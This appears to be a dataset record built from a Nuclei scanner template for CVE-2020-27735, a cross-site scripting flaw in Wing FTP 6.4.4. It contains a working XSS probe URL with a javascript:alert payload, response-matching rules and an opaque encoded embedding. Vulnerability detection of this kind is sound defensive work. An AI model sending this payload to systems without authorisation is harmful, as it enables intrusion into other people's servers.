# Slot: e2befdd3fb10fc1d
## Domain
security/nuclei/medium

## Invariant
Wing FTP 6.4.4 - Cross-Site Scripting

## Context
tags: cve, cve2020, xss, wing-ftp, wftpserver, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2020/CVE-2020-27735.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/help/english/index.html?javascript:alert(document.domain)']

## Gate
- word part=body values=['<frame name="hmcontent" src="javascript:alert(document.domain)" title="Content frame">'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
6eYC9hMC8Bf3/w78/xUEBu8L/AEMChHn3w3/8f3KB/P1/g0L9f0HFRML8gn+7v4HA/8M/AMGAPsTAvL29ATIFQcYA+v5+PMU/xgLFPLnD/oBBgf8Bf8AFx4M7OYk++IGGO/ne/oJ8/oK9OrsBwf9BhzuAuTy/wIHA/kIAgESBBT5FPb8EgcFDQ8JF/X1+QH6+R3mFv32/Sfs/e0BEw/6CgT1+SkKz/8dBwjr7gTq7/8FFxkL/v30HgcG8P358ufw9A0NDgMBBuU5Cgn+2v/99vwF7AgS+N0G9xwGCOYN84H0/Pzr+gYFAhciF/nT+f8X6vME9+nt9AH2LwwT9QkFCeESCP4IAfr4AgbWAvH39RIE/gv4ExIJ9AH6BhED8fQgABT2Ju/0If8JBwfsBPsFFgAK9f4D9/gY/PLq3gMN/Z38D/7t9BTp5wr2DfcGCB8Z7wr1/fQ2EgT++Rr/D/70G/r5FAj5EPDtDAb1+OoIBgL1CxXv9QwU+uv1CwX7Bw7+

## Metadata
- source: marked
- severity: medium
